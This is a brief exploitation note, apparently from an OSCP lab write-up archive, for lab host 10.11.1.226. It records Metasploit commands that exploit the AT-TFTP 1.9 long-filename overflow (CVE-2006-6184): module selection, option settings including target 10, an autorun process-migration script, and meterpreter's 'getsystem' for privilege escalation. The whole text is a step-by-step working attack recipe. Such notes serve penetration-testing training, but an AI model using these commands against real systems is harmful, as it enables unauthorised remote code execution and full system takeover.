# command

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/lab/10.11.1.226/command.txt`
> Category: `misc`

Allied Telesyn TFTP (AT-TFTP) Server/Daemon 1.9 - Long Filename Overflow - CVE-2006-6184

use exploit/windows/tftp/attftp_long_filename

set LHOST
set RHOSTS
set RPORT
set target 10
set AUTORUNSCRIPT post/windows/manage/migrate

privesc:

meterpreter > getsystem
